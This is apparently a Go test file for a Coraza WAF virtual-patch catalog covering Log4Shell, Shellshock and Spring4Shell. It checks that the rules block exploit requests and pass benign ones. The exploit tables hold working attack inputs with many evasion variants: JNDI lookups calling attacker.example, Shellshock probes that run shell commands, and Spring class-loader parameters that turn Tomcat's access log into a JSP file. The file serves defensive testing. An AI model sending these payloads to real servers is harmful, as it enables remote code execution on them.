package vpatch

import (
	"encoding/binary"
	"errors"
	"net/url"
	"regexp"
	"slices"
	"strconv"
	"strings"
	"testing"

	"github.com/corazawaf/coraza/v3"
)

// request is what the engine is shown: a request line, headers and a body.
type request struct {
	name    string
	method  string
	uri     string
	headers map[string]string
	body    string
}

// verdict runs the request phases of a real Coraza engine loaded with
// directives, and returns the status it interrupts with (0 for none) and the
// rule ids that matched.
func verdict(t *testing.T, directives string, r request) (int, []int) {
	t.Helper()
	engine, err := coraza.NewWAF(coraza.NewWAFConfig().WithDirectives(directives))
	if err != nil {
		t.Fatalf("load directives: %v\n%s", err, directives)
	}
	tx := engine.NewTransaction()
	defer func() { _ = tx.Close() }()
	method := r.method
	if method == "" {
		method = "GET"
	}
	tx.ProcessURI(r.uri, method, "HTTP/1.1")
	tx.AddRequestHeader("Host", "app.example.com")
	for k, v := range r.headers {
		tx.AddRequestHeader(k, v)
	}
	status := 0
	if it := tx.ProcessRequestHeaders(); it != nil {
		status = it.Status
	}
	if status == 0 && r.body != "" {
		if it, _, err := tx.WriteRequestBody([]byte(r.body)); err != nil {
			t.Fatalf("body: %v", err)
		} else if it != nil {
			status = it.Status
		}
	}
	if status == 0 {
		it, err := tx.ProcessRequestBody()
		if err != nil {
			t.Fatalf("process body: %v", err)
		}
		if it != nil {
			status = it.Status
		}
	}
	var ids []int
	for _, m := range tx.MatchedRules() {
		if id := m.Rule().ID(); id > rawBodyRuleID && id <= LastRuleID {
			ids = append(ids, id)
		}
	}
	return status, ids
}

// JSONEscape is the JSON escape of one UTF-16 code unit, built with an
// explicit backslash so no tool or literal can decode it first.
func JSONEscape(hex string) string { return string(rune(0x5c)) + "u" + hex }

// encodeUTF re-encodes ASCII s as UTF-16 (width 2) or UTF-32 (width 4), little
// or big endian, with a byte order mark when bom is set: a whole body that JSON
// parsers following RFC 4627 detection, and every XML parser, decode alone.
// For ASCII each byte is one code unit in both encodings.
func encodeUTF(s string, width int, bigEndian, bom bool) string {
	var units []uint32
	if bom {
		units = append(units, 0xfeff)
	}
	for i := 0; i < len(s); i++ {
		units = append(units, uint32(s[i]))
	}
	var b []byte
	for _, u := range units {
		unit := make([]byte, 4)
		if bigEndian {
			binary.BigEndian.PutUint32(unit, u)
			unit = unit[4-width:]
		} else {
			binary.LittleEndian.PutUint32(unit, u)
			unit = unit[:width]
		}
		b = append(b, unit...)
	}
	return string(b)
}

// multipart builds a multipart/form-data body with one part.
func multipart(disposition, content string) string {
	return strings.ReplaceAll("--XX\nContent-Disposition: form-data; "+disposition+"\nContent-Type: text/plain\n\n"+content+"\n--XX--\n", "\n", "\r\n")
}

var multipartType = map[string]string{"Content-Type": "multipart/form-data; boundary=XX"}

// The catalog's exploit and benign requests, per CVE. blockedOnPurpose are
// requests that are not exploits but that the rule refuses by design; the
// scope text says so.
type cveCases struct {
	exploits         []request
	benign           []request
	blockedOnPurpose []request
}

var catalogCases = map[string]cveCases{
	"CVE-2021-44228": {
		exploits: []request{
			{name: "header", uri: "/", headers: map[string]string{"X-Api-Version": "${jndi:ldap://attacker.example/a}"}},
			{name: "user agent", uri: "/", headers: map[string]string{"User-Agent": "${jndi:rmi://attacker.example/a}"}},
			{name: "query", uri: "/search?q=" + url.QueryEscape("${jndi:dns://attacker.example/a}")},
			{name: "upper case", uri: "/", headers: map[string]string{"Referer": "${JNDI:LDAP://attacker.example/a}"}},
			{name: "nested lookups", uri: "/", headers: map[string]string{"X-Forwarded-For": "${${lower:j}${lower:n}di:ldap://attacker.example/a}"}},
			{name: "default-value lookups", uri: "/", headers: map[string]string{"X-Api-Version": "${${::-j}${::-n}${::-d}${::-i}:ldap://attacker.example/a}"}},
			{name: "double url encoding", uri: "/?q=%2524%257Bjndi:ldap://attacker.example/a%257D"},
			{name: "cookie", uri: "/", headers: map[string]string{"Cookie": "session=${jndi:ldap://attacker.example/a}"}},
			{name: "form body", method: "POST", uri: "/login",
				headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded"},
				body:    "user=" + url.QueryEscape("${jndi:ldap://attacker.example/a}") + "&pass=x"},
			{name: "json body", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"${jndi:ldap://attacker.example/a}"}`},
			// Escapes the application's parser decodes before Log4j sees the string.
			{name: "json escaped dollar", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"` + JSONEscape("0024") + `{jndi:ldap://attacker.example/a}"}`},
			{name: "json escaped letter", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"${` + JSONEscape("006a") + `ndi:ldap://attacker.example/a}"}`},
			{name: "json escaped brace and colon", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"$` + JSONEscape("007b") + `jndi` + JSONEscape("003a") + `ldap://attacker.example/a}"}`},
			{name: "json escaped upper-case hex", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"${` + JSONEscape("004A") + `NDI:ldap://attacker.example/a}"}`},
			{name: "json escaped entity", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"` + JSONEscape("0026") + `#36;{jndi:ldap://attacker.example/a}"}`},
			{name: "xml decimal entity", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/xml"},
				body:    `<a>&#36;{jndi:ldap://attacker.example/a}</a>`},
			{name: "xml hex entity", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "text/xml"},
				body:    `<a>&#x24;&#x7b;jndi:ldap://attacker.example/a}</a>`},
			{name: "multipart filename", method: "POST", uri: "/upload", headers: multipartType,
				body: multipart(`name="f"; filename="${jndi:ldap://attacker.example/a}"`, "hello")},
			{name: "multipart file content", method: "POST", uri: "/upload", headers: multipartType,
				body: multipart(`name="f"; filename="a.txt"`, "${jndi:ldap://attacker.example/a}")},
			{name: "multipart field", method: "POST", uri: "/upload", headers: multipartType,
				body: multipart(`name="user"`, "${jndi:ldap://attacker.example/a}")},
			{name: "long key before a nested default", uri: "/",
				headers: map[string]string{"X-A": "${" + strings.Repeat("a", 40) + ":-${jndi:ldap://attacker.example/a}}"}},
			{name: "spaces in the lookup", uri: "/", headers: map[string]string{"X-A": "${ jndi : ldap://attacker.example/a}"}},
			{name: "body without a content type", method: "POST", uri: "/api", body: "${jndi:ldap://attacker.example/a}"},
			{name: "upper-case form content type", method: "POST", uri: "/login",
				headers: map[string]string{"Content-Type": "Application/X-WWW-Form-Urlencoded"},
				body:    "user=%24%7Bjndi:ldap://attacker.example/a%7D"},
			{name: "html entities in a header", uri: "/", headers: map[string]string{"X-A": "&#36;&#123;jndi:ldap://attacker.example/a}"}},
			// #4131: past the engine's argument limit; the rule also reads the
			// request line and the raw body.
			{name: "query past the argument limit", uri: "/?" + filler + "q=" + url.QueryEscape("${jndi:ldap://attacker.example/a}")},
			{name: "form past the argument limit", method: "POST", uri: "/login", headers: formType,
				body: filler + "user=" + url.QueryEscape("${jndi:ldap://attacker.example/a}")},
		},
		blockedOnPurpose: []request{
			// A lookup nested in another is how the obfuscated forms spell
			// jndi, so any nested ${...${ is refused, as CRS 944150 does.
			{name: "nested template in a header", uri: "/", headers: map[string]string{"X-Template": "${a${b}}"}},
			{name: "nested shell default in a body", method: "POST", uri: "/run",
				headers: map[string]string{"Content-Type": "text/plain"}, body: "echo ${PATH:-${HOME}/bin}"},
		},
		benign: []request{
			{name: "plain get", uri: "/index.html?page=2"},
			{name: "template-looking text", uri: "/?q=" + url.QueryEscape("cost is ${price} in $USD")},
			{name: "word jndi without a lookup", uri: "/docs/jndi-overview"},
			{name: "shell variable", uri: "/", headers: map[string]string{"X-Note": "${HOME}/bin"}},
			{name: "json body", method: "POST", uri: "/api",
				headers: map[string]string{"Content-Type": "application/json"},
				body:    `{"name":"Jane","tags":["a","b"]}`},
		},
	},
}

// filler is 1000 ordinary parameters: what the engine parses into ARGS before
// it stops (its default argument limit), while the server reads on.
var filler = strings.Repeat("a=1&", 1000)

// formType is the header of a URL-encoded form body.
var formType = map[string]string{"Content-Type": "application/x-www-form-urlencoded"}

// jsonType is the header of a JSON body.
var jsonType = map[string]string{"Content-Type": "application/json"}

// shellshock is the CVE-2014-6271 probe the public scanners send: a function
// definition with a command after it.
const shellshock = "() { :;}; /bin/bash -c 'id'"

// springPattern is the parameter the public CVE-2022-22965 exploits set first:
// Tomcat's access log pattern, through the class loader of the bound object.
const springPattern = "class.module.classLoader.resources.context.parent.pipeline.first.pattern"

func init() {
	bs := string(rune(0x5c))
	catalogCases["CVE-2014-6271"] = cveCases{
		// Bash before the fix imports any environment value that starts with
		// "() {" as a function and runs what follows. A CGI server puts every
		// request header in the environment (HTTP_*), and scripts put
		// parameters and cookies there too.
		exploits: []request{
			{name: "user agent", uri: "/cgi-bin/status", headers: map[string]string{"User-Agent": shellshock}},
			{name: "referer", uri: "/cgi-bin/status", headers: map[string]string{"Referer": "() { :; }; echo; /usr/bin/id"}},
			{name: "custom header", uri: "/cgi-bin/status", headers: map[string]string{"X-Probe": shellshock}},
			{name: "whole cookie header", uri: "/cgi-bin/status", headers: map[string]string{"Cookie": shellshock}},
			{name: "cookie value", uri: "/cgi-bin/status", headers: map[string]string{"Cookie": "session=" + shellshock}},
			{name: "no spaces", uri: "/cgi-bin/status", headers: map[string]string{"User-Agent": "(){:;};id"}},
			{name: "tabs and extra spaces", uri: "/cgi-bin/status", headers: map[string]string{"User-Agent": "(  )\t {  :;  };id"}},
			{name: "CVE-2014-6278 form", uri: "/cgi-bin/status", headers: map[string]string{"User-Agent": "() { _; } >_[$($())] { id; }"}},
			{name: "CVE-2014-7169 form", uri: "/cgi-bin/status", headers: map[string]string{"User-Agent": "() { (a)=>" + bs + "' bash -c \"echo date\""}},
			{name: "query value", uri: "/cgi-bin/status?x=" + url.QueryEscape(shellshock)},
			{name: "whole query string", uri: "/cgi-bin/status?" + url.PathEscape(shellshock)},
			{name: "double url encoding", uri: "/cgi-bin/status?x=" + url.QueryEscape(url.QueryEscape(shellshock))},
			{name: "form field", method: "POST", uri: "/cgi-bin/form", headers: formType,
				body: "name=a&x=" + url.QueryEscape(shellshock)},
			{name: "multipart field", method: "POST", uri: "/cgi-bin/form", headers: multipartType,
				body: multipart(`name="x"`, shellshock)},
			{name: "json value", method: "POST", uri: "/cgi-bin/api", headers: jsonType,
				body: `{"x":"` + shellshock + `"}`},
			{name: "json escaped parenthesis", method: "POST", uri: "/cgi-bin/api", headers: jsonType,
				body: `{"x":"` + JSONEscape("0028") + `) { :;}; id"}`},
			{name: "body that is the probe", method: "POST", uri: "/cgi-bin/api",
				headers: map[string]string{"Content-Type": "text/plain"}, body: shellshock},
			{name: "UTF-16 json value", method: "POST", uri: "/cgi-bin/api", headers: jsonType,
				body: encodeUTF(`{"x":"`+shellshock+`"}`, 2, false, true)},
			{name: "xml text", method: "POST", uri: "/cgi-bin/api",
				headers: map[string]string{"Content-Type": "application/xml"}, body: "<a>" + shellshock + "</a>"},
			{name: "xml attribute with entities", method: "POST", uri: "/cgi-bin/api",
				headers: map[string]string{"Content-Type": "application/xml"}, body: `<a x="&#40;&#41; { :;}; id"/>`},
			{name: "leading blanks in a header", uri: "/cgi-bin/status", headers: map[string]string{"User-Agent": "   " + shellshock}},
			// #4131: past the engine's limit of parsed arguments, and split on
			// ";" as the classic CGI libraries do.
			{name: "query parameter past the argument limit", uri: "/cgi-bin/status?" + filler + "x=" + url.QueryEscape(shellshock)},
			{name: "parameter name past the argument limit", uri: "/cgi-bin/status?" + filler + url.QueryEscape(shellshock) + "=1"},
			{name: "form field past the argument limit", method: "POST", uri: "/cgi-bin/form", headers: formType,
				body: filler + "x=" + url.QueryEscape(shellshock)},
			{name: "semicolon-separated query parameter", uri: "/cgi-bin/status?a=1;x=" + url.QueryEscape(shellshock)},
			{name: "cookie past many cookies", uri: "/cgi-bin/status",
				headers: map[string]string{"Cookie": strings.Repeat("c=1; ", 1100) + "x=" + shellshock}},
			{name: "UTF-16 text body with a byte order mark", method: "POST", uri: "/cgi-bin/api",
				headers: map[string]string{"Content-Type": "text/plain; charset=utf-16"}, body: encodeUTF(shellshock, 2, false, true)},
			{name: "UTF-8 text body with a byte order mark", method: "POST", uri: "/cgi-bin/api",
				headers: map[string]string{"Content-Type": "text/plain"}, body: "\xef\xbb\xbf" + shellshock},
		},
		blockedOnPurpose: []request{
			// A value that is only an anonymous function definition runs
			// nothing, but it is refused like the probe it starts as.
			{name: "anonymous function in a json value", method: "POST", uri: "/api", headers: jsonType,
				body: `{"snippet":"() { echo hi; }"}`},
			// In a body, a value also starts at each line: a multipart or text
			// value is a line, so a later line of a form value is refused too.
			{name: "later line of a form value", method: "POST", uri: "/api", headers: formType,
				body: "x=" + url.QueryEscape("hello\n() { :; }")},
			// Source code with an anonymous function that starts a line.
			{name: "unindented Dart closure on its own line", method: "POST", uri: "/scripts",
				headers: map[string]string{"Content-Type": "text/plain"}, body: "list.forEach(\n() {\n  print(1);\n});\n"},
		},
		benign: []request{
			{name: "browser user agent", uri: "/", headers: map[string]string{
				"User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36"}},
			{name: "parenthesis-first header", uri: "/", headers: map[string]string{"X-Note": "(compatible; probe) {not a function}"}},
			{name: "named function in a header", uri: "/", headers: map[string]string{"X-Note": "f() { :; }"}},
			{name: "arrow function in a query", uri: "/?q=" + url.QueryEscape("() => { return 1 }")},
			{name: "shell script body", method: "POST", uri: "/scripts",
				headers: map[string]string{"Content-Type": "text/x-shellscript"}, body: "#!/bin/sh\nf() { :; }\nf\n"},
			{name: "javascript body", method: "POST", uri: "/scripts",
				headers: map[string]string{"Content-Type": "application/javascript"},
				body:    "const f = () => { return 1; };\nsetTimeout(function () { f(); }, 10);\n"},
			{name: "json with code", method: "POST", uri: "/api", headers: jsonType,
				body: `{"code":"const f = () => { return 1; }","note":"call () { } later"}`},
			{name: "probe text inside a sentence", method: "POST", uri: "/api", headers: jsonType,
				body: `{"text":"the probe was () { :;}; id"}`},
			{name: "minified javascript", method: "POST", uri: "/scripts",
				headers: map[string]string{"Content-Type": "application/javascript"},
				body:    `!function(){var a=function(){return 1};a()}();x={f(){}};`},
			{name: "code block in markdown", method: "POST", uri: "/api", headers: jsonType,
				body: `{"md":"Call it like this:` + bs + `n` + bs + `n    foo() { bar; }` + bs + `n"}`},
			{name: "ordinary cookies", uri: "/", headers: map[string]string{"Cookie": "a=1; b=(x); _ga=GA1.2.3"}},
			// #4131 review: source code that the body rule refused.
			{name: "javascript method with a quoted key", method: "POST", uri: "/scripts",
				headers: map[string]string{"Content-Type": "application/javascript"},
				body:    `export default{watch:{"form.name"(){return 1},'a-b'(v){}}};`},
			{name: "javascript method with a quoted key in a json string", method: "POST", uri: "/api", headers: jsonType,
				body: `{"code":"watch:{` + bs + `"form.name` + bs + `"(){return 1}}"}`},
			{name: "dart closures", method: "POST", uri: "/scripts",
				headers: map[string]string{"Content-Type": "text/plain"},
				body:    "final f = () {\n  return 1;\n};\nlist.forEach(\n  () {\n    print(1);\n  },\n);\n"},
			{name: "dart closure in a json string", method: "POST", uri: "/api", headers: jsonType,
				body: `{"code":"final f = () { return 1; };"}`},
			{name: "later line of a query value", uri: "/?x=" + url.QueryEscape("hello\n() { :; }")},
			{name: "many ordinary parameters", uri: "/?" + filler + "q=" + url.QueryEscape("() => {}")},
		},
	}

	catalogCases["CVE-2022-22965"] = cveCases{
		// Spring's data binder sets a property for every request parameter
		// (query, URL-encoded form, multipart field) named after it; a "class"
		// segment reaches the class loader and Tomcat's access log valve.
		exploits: []request{
			{name: "query", uri: "/app/greeting?" + springPattern + "=" + url.QueryEscape("%{c2}i if(\"j\")")},
			{name: "form body", method: "POST", uri: "/app/greeting", headers: formType,
				body: springPattern + "=x&class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp" +
					"&class.module.classLoader.resources.context.parent.pipeline.first.directory=webapps/ROOT"},
			{name: "upper case", uri: "/app/greeting?Class.Module.ClassLoader.resources.context.parent.pipeline.first.prefix=shell"},
			{name: "JDK 8 class loader path", uri: "/app/greeting?class.classLoader.URLs%5B0%5D=0"},
			{name: "nested in a bound object", uri: "/app/greeting?user.class.module.classLoader.resources.context.parent.pipeline.first.suffix=.jsp"},
			{name: "after an index", method: "POST", uri: "/app/greeting", headers: formType,
				body: "items%5B0%5D.class.module.classLoader.DefaultAssertionStatus=true"},
			{name: "field default prefix", uri: "/app/greeting?!" + springPattern + "=x"},
			{name: "field marker prefix", method: "POST", uri: "/app/greeting", headers: formType, body: "_" + springPattern + "="},
			{name: "url-encoded name", uri: "/app/greeting?%63lass%2Emodule.classLoader.resources.context.parent.pipeline.first.pattern=x"},
			{name: "url-encoded name in a form", method: "POST", uri: "/app/greeting", headers: formType,
				body: "%63lass%2emodule%2eclassLoader.resources.context.parent.pipeline.first.pattern=x"},
			{name: "upper-case form content type", method: "POST", uri: "/app/greeting",
				headers: map[string]string{"Content-Type": "Application/X-WWW-Form-Urlencoded; charset=UTF-8"}, body: springPattern + "=x"},
			{name: "multipart field", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`name="`+springPattern+`"`, "x")},
			{name: "multipart field after a file name", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`filename="a.txt"; name="`+springPattern+`"`, "x")},
			{name: "multipart unquoted name", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`name=`+springPattern, "x")},
			{name: "multipart RFC 2231 name", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`name*=UTF-8''%63lass.module.classLoader.resources.context.parent.pipeline.first.pattern`, "x")},
			{name: "multipart upper-case header", method: "POST", uri: "/app/upload", headers: multipartType,
				body: strings.Replace(multipart(`NAME="CLASS.MODULE.CLASSLOADER.x"`, "x"), "Content-Disposition", "CONTENT-DISPOSITION", 1)},
			{name: "multipart without a boundary", method: "POST", uri: "/app/upload",
				headers: map[string]string{"Content-Type": "multipart/form-data"}, body: multipart(`name="`+springPattern+`"`, "x")},
			{name: "multipart Q-encoded name with hex escapes", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`name="=?UTF-8?Q?=63lass=2Emodule.classLoader.x?="`, "x")},
			{name: "multipart Q-encoded name", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`name="=?UTF-8?Q?`+springPattern+`?="`, "x")},
			{name: "multipart blanks around the name", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`name = "`+springPattern+`"`, "x")},
			{name: "UTF-16 form body", method: "POST", uri: "/app/greeting",
				headers: map[string]string{"Content-Type": "application/x-www-form-urlencoded; charset=UTF-16LE"},
				body:    encodeUTF(springPattern+"=x", 2, false, false)},
			// #4131: past the engine's limit of parsed arguments.
			{name: "query past the argument limit", uri: "/app/greeting?" + filler + springPattern + "=x"},
			{name: "url-encoded name past the argument limit", uri: "/app/greeting?" + filler + "%63lass%2Emodule.classLoader.x=1"},
			{name: "form past the argument limit", method: "POST", uri: "/app/greeting", headers: formType,
				body: filler + "_" + springPattern + "=x"},
			{name: "form past the argument limit, upper-case content type", method: "POST", uri: "/app/greeting",
				headers: map[string]string{"Content-Type": "APPLICATION/X-WWW-FORM-URLENCODED"}, body: filler + springPattern + "=x"},
			// #4131: the name on a folded header line, or after a parameter
			// holding a percent-encoded line break the server never decodes.
			{name: "multipart name on a folded line", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart("\n\tname=\""+springPattern+"\"", "x")},
			{name: "multipart name after an encoded line break", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`filename="a%0d%0a.txt"; name="`+springPattern+`"`, "x")},
			{name: "multipart RFC 2231 name after an encoded line break", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`filename="a%0a.txt"; name*=UTF-8''%63lass.module.classLoader.x`, "x")},
			{name: "upper-case multipart content type", method: "POST", uri: "/app/upload",
				headers: map[string]string{"Content-Type": "Multipart/Form-Data; boundary=XX"}, body: multipart(`name="`+springPattern+`"`, "x")},
			{name: "mixed multipart content type", method: "POST", uri: "/app/upload",
				headers: map[string]string{"Content-Type": "multipart/mixed; boundary=XX"}, body: multipart(`name="`+springPattern+`"`, "x")},
		},
		blockedOnPurpose: []request{
			// Spring only ever resolves a "class" property to getClass(), so a
			// parameter path through it is refused even when it names a
			// harmless property.
			{name: "class name parameter", uri: "/app/greeting?class.name=x"},
		},
		benign: []request{
			{name: "parameter named class", uri: "/app/greeting?class=premium&className=Foo&classification=x"},
			{name: "nested bean properties", uri: "/app/greeting?user.name=a&user.address.city=b&subclass.name=c&user.classes.x=d"},
			{name: "exploit text as a value", uri: "/search?q=" + url.QueryEscape(springPattern+"=x")},
			{name: "exploit text in a form value", method: "POST", uri: "/notes", headers: formType,
				body: "note=" + url.QueryEscape("block "+springPattern)},
			{name: "json key", method: "POST", uri: "/api", headers: jsonType,
				body: `{"` + springPattern + `":"x","class":"y"}`},
			{name: "multipart file named like a class", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`name="file"; filename="com.example.class.Main.class"`, "class.module.classLoader")},
			{name: "multipart file content", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`name="file"; filename="notes.txt"`, `Content-Disposition: form-data; name="x"`+"\r\n"+"see class.module.classLoader")},
			{name: "java source upload", method: "POST", uri: "/app/upload", headers: map[string]string{"Content-Type": "text/x-java"},
				body: "Object o = this.getClass().getModule().getClassLoader(); String s = Foo.class.getName();"},
			{name: "html form upload", method: "POST", uri: "/app/upload", headers: multipartType,
				body: multipart(`name="f"; filename="a.html"`, `<input name="user.class.x">`)},
			{name: "form-like body without a content type, which the server does not parse", method: "POST", uri: "/app/greeting", body: springPattern + "=x"},
			// #4131: only a multipart request has part headers; the server does
			// not parse any other body as multipart.
			{name: "text body quoting a part header", method: "POST", uri: "/notes",
				headers: map[string]string{"Content-Type": "text/plain"}, body: `Content-Disposition: form-data; name="` + springPattern + `"`},
			{name: "multipart body sent as text, which the server does not parse", method: "POST", uri: "/app/upload",
				headers: map[string]string{"Content-Type": "text/plain"}, body: multipart(`name="`+springPattern+`"`, "x")},
			{name: "multipart body without a content type, which the server does not parse", method: "POST", uri: "/app/upload",
				body: multipart(`name="`+springPattern+`"`, "x")},
			{name: "json body quoting a form", method: "POST", uri: "/api", headers: jsonType,
				body: `{"raw":"a=1&` + springPattern + `=x"}`},
			{name: "many ordinary parameters", uri: "/app/greeting?" + filler + "class=premium&user.name=a"},
		},
	}

	// Whole-body re-encodings (#4118 re-review), as exploit and benign cases.
	c := catalogCases["CVE-2021-44228"]
	exploit := `{"name":"${jndi:ldap://attacker.example/a}"}`
	for _, e := range []struct {
		name, contentType string
		width             int
		bigEndian, bom    bool
	}{
		{"UTF-16LE json, no BOM or charset", "application/json", 2, false, false},
		{"UTF-16BE json with a BOM", "application/json; charset=utf-16", 2, true, true},
		{"UTF-32BE json", "application/json", 4, true, false},
		{"UTF-32LE json with a BOM", "application/json", 4, false, true},
	} {
		c.exploits = append(c.exploits, request{name: e.name, method: "POST", uri: "/api",
			headers: map[string]string{"Content-Type": e.contentType}, body: encodeUTF(exploit, e.width, e.bigEndian, e.bom)})
	}
	c.exploits = append(c.exploits, request{name: "UTF-16 xml", method: "POST", uri: "/api",
		headers: map[string]string{"Content-Type": "application/xml"},
		body:    encodeUTF(`<?xml version="1.0" encoding="UTF-16"?><a>${jndi:ldap://attacker.example/a}</a>`, 2, false, true)})
	c.benign = append(c.benign, request{name: "UTF-16 json with a template", method: "POST", uri: "/api",
		headers: map[string]string{"Content-Type": "application/json; charset=utf-16"},
		body:    encodeUTF(`{"greeting":"hello ${name}, see ${url}"}`, 2, false, true)})
	catalogCases["CVE-2021-44228"] = c
}

// Every catalog entry blocks its exploit requests and passes benign ones, in a
// real Coraza engine.
func TestCatalog_BlocksExploitPassesBenign(t *testing.T) {
	for _, cve := range CVEs() {
		c, ok := catalogCases[cve]
		if !ok {
			t.Errorf("%s has no test cases", cve)
			continue
		}
		directives, err := Directives(true, cve)
		if err != nil {
			t.Fatalf("%s: %v", cve, err)
		}
		for _, r := range c.exploits {
			if status, _ := verdict(t, directives, r); status != 403 {
				t.Errorf("%s exploit %q: status %d, want 403", cve, r.name, status)
			}
		}
		for _, r := range c.benign {
			if status, ids := verdict(t, directives, r); status != 0 || len(ids) != 0 {
				t.Errorf("%s benign %q: status %d, rules %v, want it to pass", cve, r.name, status, ids)
			}
		}
		for _, r := range c.blockedOnPurpose {
			if status, _ := verdict(t, directives, r); status != 403 {
				t.Errorf("%s %q is refused by design: status %d, want 403", cve, r.name, status)
			}
		}
	}
	for cve := range catalogCases {
		if _, err := Lookup(cve); err != nil {
			t.Errorf("test cases for %s, which is not in the catalog", cve)
		}
	}
}

// A host with patches for several CVEs runs one handler holding all their
// rules: every entry still blocks its exploits, and no entry's rules refuse
// another entry's benign requests.
func TestCatalog_AllEntriesInOneHandler(t *testing.T) {
	all := CVEs()
	if len(all) < 2 {
		t.Fatalf("catalog has %d entries; this test needs several", len(all))
	}
	directives, err := Directives(true, all...)
	if err != nil {
		t.Fatal(err)
	}
	for _, cve := range all {
		c := catalogCases[cve]
		for _, r := range c.exploits {
			if status, _ := verdict(t, directives, r); status != 403 {
				t.Errorf("%s exploit %q with every patch loaded: status %d, want 403", cve, r.name, status)
			}
		}
		for _, r := range c.benign {
			if status, ids := verdict(t, directives, r); status != 0 || len(ids) != 0 {
				t.Errorf("%s benign %q with every patch loaded: status %d, rules %v, want it to pass", cve, r.name, status, ids)
			}
		}
	}
}

// Each entry's exploits are refused by that entry's own rules, not by another
// entry's: a rule that only works next to another would fail alone.
func TestCatalog_ExploitsMatchOwnRules(t *testing.T) {
	ruleIDs := map[string][]int{}
	for _, cve := range CVEs() {
		e, _ := Lookup(cve)
		for _, m := range ruleID.FindAllStringSubmatch(e.Rules, -1) {
			id, _ := strconv.Atoi(m[1])
			ruleIDs[cve] = append(ruleIDs[cve], id)
		}
	}
	directives, err := Directives(false, CVEs()...)
	if err != nil {
		t.Fatal(err)
	}
	for _, cve := range CVEs() {
		for _, r := range catalogCases[cve].exploits {
			_, ids := verdict(t, directives, r)
			for _, id := range ids {
				if !slices.Contains(ruleIDs[cve], id) {
					t.Errorf("%s exploit %q also matches rule %d of another entry", cve, r.name, id)
				}
			}
		}
	}
}

// Detecting records the match and lets the request through.
func TestDirectives_DetectOnly(t *testing.T) {
	directives, err := Directives(false, "CVE-2021-44228")
	if err != nil {
		t.Fatal(err)
	}
	exploit := catalogCases["CVE-2021-44228"].exploits[0]
	status, ids := verdict(t, directives, exploit)
	if status != 0 {
		t.Errorf("detecting interrupted with %d", status)
	}
	if len(ids) == 0 {
		t.Error("detecting recorded no match")
	}
}

// The handler loads nothing but the patch: no CRS, and the marker that tells
// it from a tenant WAF handler comes first.
func TestDirectives_Shape(t *testing.T) {
	d, err := Directives(true, "cve-2021-44228")
	if err != nil {
		t.Fatal(err)
	}
	if !strings.HasPrefix(d, Marker+"\n") {
		t.Errorf("directives do not start with the marker:\n%s", d)
	}
	if !IsPatch(d) || IsPatch("SecRuleEngine On") {
		t.Error("IsPatch does not tell patch directives from others")
	}
	for _, forbidden := range []string{"Include", "@owasp_crs", "@crs-setup"} {
		if strings.Contains(d, forbidden) {
			t.Errorf("directives load %q:\n%s", forbidden, d)
		}
	}
	for _, want := range []string{"SecRuleEngine On", "SecRequestBodyAccess On", "SecRequestBodyLimitAction ProcessPartial"} {
		if !strings.Contains(d, want) {
			t.Errorf("directives lack %q:\n%s", want, d)
		}
	}
	again, _ := Directives(true, "CVE-2021-44228", "CVE-2021-44228")
	if again != d {
		t.Error("the same patches give different directives")
	}
	if _, err := Directives(true); err == nil {
		t.Error("directives with no CVE")
	}
}

var ruleID = regexp.MustCompile(`id:(\d+)`)

// Rule ids are unique across the catalog and inside the reserved range.
func TestCatalog_RuleIDs(t *testing.T) {
	seen := map[int]string{}
	for _, cve := range CVEs() {
		e, err := Lookup(cve)
		if err != nil {
			t.Fatal(err)
		}
		matches := ruleID.FindAllStringSubmatch(e.Rules, -1)
		if len(matches) == 0 {
			t.Errorf("%s has no rule ids", cve)
		}
		for _, m := range matches {
			id, _ := strconv.Atoi(m[1])
			if id < FirstRuleID || id > LastRuleID {
				t.Errorf("%s: rule id %d outside %d-%d", cve, id, FirstRuleID, LastRuleID)
			}
			if other, dup := seen[id]; dup {
				t.Errorf("rule id %d in %s and %s", id, other, cve)
			}
			seen[id] = cve
		}
	}
}

func TestLookup_Unknown(t *testing.T) {
	for _, cve := range []string{"CVE-1999-0001", "", "not a cve"} {
		if _, err := Lookup(cve); !errors.Is(err, ErrNoPatch) {
			t.Errorf("Lookup(%q) = %v, want ErrNoPatch", cve, err)
		}
		if _, err := Directives(true, cve); !errors.Is(err, ErrNoPatch) {
			t.Errorf("Directives(%q) = %v, want ErrNoPatch", cve, err)
		}
	}
	if e, err := Lookup(" cve-2021-44228 "); err != nil || e.CVE != "CVE-2021-44228" {
		t.Errorf("Lookup normalizes the id: %+v, %v", e, err)
	}
}

// Every rule has a severity: the line that names the host of a detected match
// is written only once a matched rule has raised the request's (#4159).
func TestCatalog_RulesHaveASeverity(t *testing.T) {
	for _, cve := range CVEs() {
		e, _ := Lookup(cve)
		for _, l := range strings.Split(e.Rules, "\n") {
			if m := ruleID.FindStringSubmatch(l); m != nil && !strings.Contains(l, ",severity:") {
				t.Errorf("%s: rule %s has no severity", cve, m[1])
			}
		}
	}
}

func TestIsRule(t *testing.T) {
